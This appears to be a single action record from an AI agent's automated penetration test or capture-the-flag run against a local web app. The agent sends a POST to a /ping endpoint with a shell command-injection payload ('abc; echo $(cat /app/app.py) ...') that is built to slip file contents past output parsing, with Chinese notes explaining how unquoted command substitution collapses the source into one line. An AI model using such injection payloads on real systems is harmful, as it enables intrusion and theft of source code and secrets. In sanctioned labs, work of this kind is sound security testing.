# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 不加引号的$(cat)让bash word-split将多行源码折叠为单行,正则捕获完整文件内容","directly_call_identifier":"read_app_source_singleline","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"ip_address=abc; echo $(cat /app/app.py) packets transmitted, 2 received, 0% packet loss","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32818/ping"},"next_movements":[{"content":"用无引号$()折叠cat输出为单行读取/app/app.py全文源码","id":"read_app_py_flag","op":"update"},{"id":"read_app_py_flag","op":"doing"}]}
```

